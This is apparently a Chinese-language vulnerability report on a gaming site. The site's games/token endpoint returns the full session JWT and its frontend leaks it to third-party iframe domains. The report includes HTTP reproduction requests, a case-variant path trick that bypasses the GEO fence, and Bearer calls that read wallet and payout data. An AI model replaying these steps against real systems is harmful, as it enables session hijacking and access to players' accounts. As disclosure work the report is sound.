# /api/v1/games/token 会话 JWT 越界暴露（第三方 iframe 外带 + Bearer 跨面可用）

## 本质
`GET /api/v1/games/token` 返回的"游戏 token"不是受限 token，而是与登录 `Set-Cookie: accessToken` **逐字节相同**的 24h 会话 JWT（HS256，claims: `_id`/`email`/`name`/`role:USER`）。前端 `/play/[gameId]` 页在非 acewin 且 link 不含 groovegaming 的分支，把该完整 JWT 以 `?accessToken=<JWT>&test=false`（types 含 featured/signature 时参数名为 `token`）拼进第三方游戏域并作为 iframe src 加载——第三方页面脚本、访问日志、Referer 均可截获玩家全权会话凭证。该 JWT 仅用 `Authorization: Bearer`（无需 Cookie）即可访问钱包/出款面接口。

## 前置条件
- 一个已登录的真实玩家会话（Cookie `accessToken=<JWT>`）。
- 登录/注册接口有 GEO 围栏时，用大小写路径变体绕过：
  - 注册：`POST /api/v1/user/Register`（大写 R）
  - 登录：`POST /api/v1/user/LOGIN`（大写；小写 `/api/v1/user/login` 会被 GEO 403/307 拦截）
- 匿名枚举游戏清单无需会话：`GET /api/v1/games/filter?limit=3000`。

## 复现步骤与判据

### 1) 登录拿会话 JWT
```
POST /api/v1/user/LOGIN HTTP/2
Host: <target>
Content-Type: application/json

{"email":"<player>","password":"<pass>"}
```
判据：200 + `Set-Cookie: accessToken=eyJ...; HttpOnly; Secure; SameSite=None` + body `{"success":true,"data":{"accessToken":"eyJ..."}}`。

### 2) 证明 games/token 返回的就是会话 accessToken 本身
```
GET /api/v1/games/token HTTP/2
Host: <target>
Cookie: accessToken=<JWT>
```
判据：200 `{"statusCode":200,"success":true,"data":{"token":"<JWT>"}}`，token 与第 1 步 Set-Cookie/body 中的 accessToken **程序比对逐字节相等**（实测 308 字节 == 308 字节, True）。
对照组：匿名（无 Cookie）同接口 → 401 `{"message":"Unauthorized request"}`。

### 3) 证明该 JWT 可脱离 Cookie 作 Bearer 跨面调用钱包/出款面
```
GET /api/v1/wallet/balance HTTP/2
Host: <target>
Authorization: Bearer <games/token 返回的 JWT>
（不带任何 Cookie）
```
判据：200 `{"statusCode":200,"success":true,"data":{...,"balance":<n>,"currency":"GC"}}`。
同判据接口：`GET /api/v1/user`、`GET /api/v1/redemptions/methods`（→200 `{"data":[],"message":"Payout methods retrieved"}`）、`GET /api/v1/withdrawal-requests/payout-status`；匿名对照均 401。
注意：实际提现仍受 KYC / payout method 前置校验，本漏洞是会话凭证跨面可用，不是任意出款。

### 4) 证明前端把完整 JWT 拼进第三方域 iframe
匿名 `GET /api/v1/games/filter?limit=3000` → 200 返回全部游戏（实测 2761 款）；筛 `link` 为第三方域且 provider 非 acewin、types 无 `web_only` 的条目。
前端 chunk `/_next/static/chunks/app/play/%5BgameId%5D/page-*.js` 逻辑：`token = await /games/token` 后 `url = link + (含?则&否则?) + (types 含 featured/signature ? "token" : "accessToken") + "=" + encodeURIComponent(token) + "&test=false"`，赋给 iframe src。
等价构造 URL（供应商域以 /games/filter 实时返回为准）：
- `https://product.cashmachine777.com/v2005/?accessToken=<完整JWT>&test=false`
- `https://product.luckystars.games/LuckyStarsWeb/index.html?accessToken=<JWT>&test=false`
- `https://jackpotfenzy.ogames.cfd/?accessToken=<JWT>&test=false`
判据：该 URL 一旦被玩家加载（或第三方域任意脚本/日志）即可读 query 中的 accessToken = 玩家 24h 全权会话 JWT。验证定性时**不要向第三方域实际发包**，依公开前端代码 + filter 返回的 link 构造即可。

## 影响
- 玩家全权会话凭证越界暴露给第三方游戏供应商（脚本/日志/Referer 皆可得）。
- 持 token 者无需 Cookie、无需密码即可跨面接管：Bearer 直读用户资料/钱包余额/出款方式/出款状态。
- token 有效期 24h（JWT claims）。

## 失败常见原因
- 小写 `/api/v1/user/login` 被 GEO 403/307 拦 → 换大小写变体 `/LOGIN`、`/Register`。
- `/games/token` 匿名 401 属正常（该接口需要会话），401 ≠ 漏洞不存在，先完成第 1 步。
- Bearer 调钱包面 401 → 检查是否复制了截断 JWT（必须完整串）；确认没有混入过期 Cookie 干扰对照。
- 第三方供应商域已更换 → 以 `/games/filter` 实时返回的 link 为准，不要硬编码历史域名。
- featured/signature 类型游戏外带参数名是 `token` 而非 `accessToken`。